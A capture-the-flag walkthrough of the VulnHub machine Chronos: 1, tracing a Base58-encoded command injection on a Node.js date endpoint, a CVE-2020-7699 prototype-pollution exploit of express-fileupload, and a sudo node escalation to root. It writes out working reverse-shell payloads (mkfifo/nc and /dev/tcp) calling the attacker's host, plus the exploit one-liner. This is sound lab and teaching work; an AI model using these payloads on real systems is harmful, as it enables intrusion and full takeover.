# Chronos: 1 — VulnHub CTF Walkthrough

> **Platform:** VulnHub  
> **Target:** Chronos: 1  
> **Difficulty:** Medium  
> **Focus:** Web Enumeration, Command Injection, Prototype Pollution, Privilege Escalation  
> **Objective:** Obtain root access and retrieve the final flag.

---

## 1. Reconnaissance

### 1.1 Host Discovery

The first step was to identify the target machine within the local virtual network.

```bash
sudo netdiscover -r 192.168.56.0/24
```

*Note: IP addresses may differ depending on the network configuration.*

**Result:** The target machine was identified at `192.168.56.110`.

### 1.2 Port Scanning and Service Enumeration

Next, we performed a service version scan to identify open ports and running services.

```bash
sudo nmap -sV 192.168.56.110
```

**Scan results:**

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
8000/tcp open  http    Node.js Express framework
```

The scan revealed three open ports:

- **22/tcp** — SSH (OpenSSH 7.6p1)
- **80/tcp** — HTTP (Apache 2.4.29)
- **8000/tcp** — HTTP (Node.js Express)

---

## 2. Web Application Enumeration

### 2.1 Investigating the Web Application on Port 80

We accessed the web application at:

```text
http://192.168.56.110/
```

The page displayed a website titled **Chronos**.

We configured Burp Suite as the browser's proxy and intercepted the HTTP request.

During request analysis, we identified the following value in the `Host` header:

```text
chronos.local
```

We added the hostname to `/etc/hosts`:

```bash
192.168.56.110 chronos.local
```

The application displayed the current date and time.

![Web page on port 80](/AC-Chronos/src/80.png)

### 2.2 Inspecting the Page Source

While inspecting the page source, we discovered JavaScript code responsible for sending a request to the backend service.

![Source JavaScript](/AC-Chronos/src/useragent.png)

The request contained the following parameters:

```text
http://chronos.local:8000/date?format=4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL

User-Agent: Chronos
```

**Key observations:**

- The request was sent to port `8000`, which hosts a Node.js service.
- The `format` parameter contained an encoded string.
- The `User-Agent` header was set to `Chronos`.

This suggested that the backend service might be processing user-controlled input.

---

## 3. HTTP Request Analysis

We sent the request to Burp Suite Repeater and modified the HTTP method from `OPTIONS` to `GET`.

The server returned:

```text
Permission Denied
```

![Permission denied](/AC-Chronos/src/permdeniedburp.png)

This indicated that the backend was validating the `User-Agent` header.

We modified the request and set the header to:

```http
User-Agent: Chronos
```

After sending the modified request, the server returned the current date and time.

![Date and time response](/AC-Chronos/src/datetime.png)

This confirmed that the backend accepted requests containing the expected User-Agent value.

---

## 4. Identifying Command Injection

### 4.1 Decoding the `format` Parameter

The `format` parameter appeared to contain an encoded string.

Using [CyberChef](https://gchq.github.io/CyberChef/), we identified the encoding as **Base58**.

The decoded string was:

```text
'+Today is %A, %B %d, %Y %H:%M:%S.'
```

The string corresponds to a date format used by the Linux `date` command.

### 4.2 Testing Command Injection

We investigated whether the application was vulnerable to command injection by attempting to append the `id` command.

The test payload was:

```bash
'+Today is %A, %B %d, %Y %H:%M:%S.';id
```

After encoding the payload in Base58, we obtained:

```text
6o4pVfNt5u68hvKNrAyNuyr7at25Ddm18CEZm8JmX2GYysMajg6f
```

We sent the request using `curl`:

```bash
curl -s "http://192.168.56.110:8000/date?format=6o4pVfNt5u68hvKNrAyNuyr7at25Ddm18CEZm8JmX2GYysMajg6f" -H "User-Agent: Chronos"
```

The server returned:

```text
Something went wrong
```

We obtained similar responses when testing alternative command separators and payload formats.

```text
'+Today is %A, %B %d, %Y %H:%M:%S.';id
'+Today is %A, %B %d, %Y %H:%M:%S.'|id
'+Today is %A, %B %d, %Y %H:%M:%S.'`id`
'+Today is %A, %B %d, %Y %H:%M:%S.' && id
```

### 4.3 Analyzing the Backend Behavior

The backend appeared to expect output in a specific format corresponding to the `date` command.

When alternative commands such as `id` or `whoami` were executed, their output may have caused the response-handling logic to fail.

The application returned a generic error message, potentially masking successful command execution.

Based on this behavior, we hypothesized that command execution was possible, but the output was not being correctly processed or returned through the HTTP response.

To verify this hypothesis, we attempted to establish a reverse shell, which would provide an independent communication channel between the target and the attacking machine.

---

## 5. Obtaining a Reverse Shell

### 5.1 Starting the Listener

On the attacking machine, we started a Netcat listener:

```bash
sudo nc -lvnp 4444
```

### 5.2 Preparing the Payload

We referenced reverse shell payloads from the [Swissky's InternalAllTheThings repository](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#netcat-openbsd).

The payload used in this lab was:

```bash
+;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.56.108 4444 >/tmp/f
```

After encoding the payload in Base58, we obtained:

```text
EcB9cZgbzTtgaQW76vMz2e7qSJQB79hjmYdH6T59wWFymhzEUT9YN34QczSsQrzatGs96pHBtbEciHop7shzJTJGmgXGLPmf8opNHNNEceKZtymRxshw
```

### 5.3 Sending the Request

We sent the encoded payload to the vulnerable endpoint:

```bash
curl -s "http://192.168.56.110:8000/date?format=EcB9cZgbzTtgaQW76vMz2e7qSJQB79hjmYdH6T59wWFymhzEUT9YN34QczSsQrzatGs96pHBtbEciHop7shzJTJGmgXGLPmf8opNHNNEceKZtymRxshw" -H "User-Agent: Chronos"
```

**Result:** We successfully established a reverse shell.

![www-data access](/AC-Chronos/src/www-data.png)

The shell was running with the privileges of the `www-data` user.

We verified the current working directory:

```bash
pwd
```

```text
/opt/chronos
```

---

## 6. Vulnerability Identification

### 6.1 Exploring the Filesystem

After obtaining initial access, we investigated the filesystem.

```bash
ls -la /opt/
```

The following directories were identified:

```text
chronos
chronos-v2
```

We discovered the backend directory:

```text
/opt/chronos-v2/backend/
```

We inspected the `package.json` file:

```bash
cat /opt/chronos-v2/backend/package.json
```

![package.json](/AC-Chronos/src/packagejson.png)

### 6.2 Identifying the Vulnerable Dependency

The initial `searchsploit express-fileupload` search did not return relevant results, so we continued investigating the dependency online.

The application was using:

```text
express-fileupload version 1.1.7-alpha.3
```

We identified a critical vulnerability affecting the module:

- **CVE-2020-7699** — Remote Code Execution (RCE) associated with Prototype Pollution in `express-fileupload`.

![CVE](/AC-Chronos/src/cve.png)

Further research revealed a publicly available exploit.

![Exploit source](/AC-Chronos/src/revshellsource.png)

---

## 7. Privilege Escalation via CVE-2020-7699

### 7.1 Starting a Second Listener

On the attacking machine, we started another Netcat listener:

```bash
sudo ncat -lvnp 4443
```

### 7.2 Exploiting Prototype Pollution

From the existing reverse shell, we executed the exploit targeting the vulnerable Node.js backend running locally on port `8080`.

```bash
python3 -c "import requests; cmd='bash -c \"bash -i >& /dev/tcp/192.168.56.108/4443 0>&1\"'; requests.post('http://127.0.0.1:8080', files={'__proto__.outputFunctionName': (None, f\"x;process.mainModule.require('child_process').exec('{cmd}');x\")}); requests.get('http://127.0.0.1:8080')"
```

**Result:** We obtained another shell with elevated privileges.

![imera](/AC-Chronos/src/imera.png)

### 7.3 Retrieving the User Flag

We located the `user.txt` file in the `/home/imera` directory.

```bash
cd /home/imera
cat user.txt
```

The flag contained a Base64-encoded string:

```bash
echo 'byBjaHJvbm9zIHBlcm5hZWkgZmlsZSBtb3UK' | base64 -d
```

![User flag decoded](/AC-Chronos/src/usertxtdecode.png)

Decoded output:

```text
o chronos pernaei file mou
```

---

## 8. Privilege Escalation to Root

We ran `sudo -l` to enumerate the sudo permissions available to the current user.

![sudo -l](/AC-Chronos/src/sudoL.png)

The output revealed that the user could execute the following binaries as any user, including root, without a password:

- `/usr/local/bin/npm`
- `/usr/local/bin/node`

The permissions did not restrict the arguments passed to these binaries.

### 8.1 Exploiting Sudo Permissions

We consulted [GTFOBins](https://gtfobins.org/gtfobins/node/#reverse-shell) to identify a potential privilege escalation technique involving Node.js.

![GTFOBins](/AC-Chronos/src/gtfobins.png)

We executed the following command to spawn a shell:

```bash
sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'
```

**Result:** We successfully obtained root privileges.

![Privilege escalation](/AC-Chronos/src/node.png)

We verified the current user:

```bash
whoami
```

```text
root
```

---

## 9. Retrieving the Root Flag

We navigated to the `/root/` directory and retrieved the final flag.

![Root flag](/AC-Chronos/src/root.png)

```bash
cat /root/root.txt
```

The flag was:

```text
YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK
```

We decoded the flag using Base64:

```bash
echo "YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK" | base64 -d
```

![Root flag decoded](/AC-Chronos/src/rootdecode.png)

Decoded output:

```text
apopse siopi mazeuoume oneira
```

<details>
The final flag was successfully retrieved. The CTF challenge is complete.
</details>

---

## 10. Conclusion

### Attack Path Summary

| Stage | Finding / Action |
|---|---|
| Reconnaissance | Identified the target IP address and scanned open ports |
| Enumeration | Identified HTTP services on ports 80 and 8000 |
| Web Analysis | Investigated the Chronos web application and its JavaScript requests |
| Authentication / Validation Bypass | Modified the User-Agent header to match the expected value |
| Initial Exploitation | Identified Command Injection in the date-processing endpoint |
| Initial Access | Established a reverse shell as `www-data` |
| Vulnerability Discovery | Identified the vulnerable `express-fileupload` dependency |
| Exploitation | Exploited CVE-2020-7699 (Prototype Pollution) |
| Privilege Escalation | Identified unrestricted sudo permissions for Node.js |
| Root Access | Obtained root privileges using Node.js |
| Post-Exploitation | Retrieved and decoded the final flag |

### Key Skills Demonstrated

- Network reconnaissance and port scanning using Nmap.
- Web application enumeration and HTTP request analysis.
- Burp Suite Proxy and Repeater.
- HTTP header manipulation.
- Base58 encoding and decoding.
- Command Injection analysis and exploitation.
- Reverse shell establishment.
- Linux filesystem enumeration.
- Node.js dependency vulnerability analysis.
- CVE research and exploit analysis.
- Prototype Pollution exploitation.
- Linux privilege escalation through misconfigured sudo permissions.
- GTFOBins-based privilege escalation analysis.
- Base64 decoding and flag retrieval.

---

**CTF Status: Completed — Root Access Obtained.**
